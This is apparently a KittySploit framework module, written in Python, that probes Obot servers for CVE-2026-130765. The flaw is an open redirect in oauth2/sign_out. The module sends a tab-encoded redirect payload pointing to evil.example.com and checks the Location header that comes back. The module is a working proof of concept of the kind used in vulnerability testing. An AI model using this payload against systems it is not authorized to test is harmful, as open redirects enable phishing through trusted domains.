#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-130765 — Obot tab-character open redirect on sign_out."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Obot CVE-2026-130765 open redirect probe",
        "description": "oauth2/sign_out reflects Location with embedded tab path.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-130765"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-130765"],
        "tags": ["obot", "open-redirect", "cve-2026-130765", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["risk_signals"],
            "chain": {
                "suggested_followups": ["scanner/http/obot_cve_2026_130765_detect"],
            },
        },
    }

    def run(self):
        r = self.http_request(
            "GET",
            "/oauth2/sign_out?rd=/%09/evil.example.com",
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 302:
            print_error("Expected 302 redirect")
            return False
        loc = str(r.headers.get("Location", ""))
        if not re.search(r"(?i)/\t/evil\.example\.com", loc):
            print_error(f"Unexpected Location: {loc}")
            return False
        print_success("Obot sign_out open redirect via tab in path")
        self.set_info(severity="medium", cve="CVE-2026-130765", location=loc)
        return True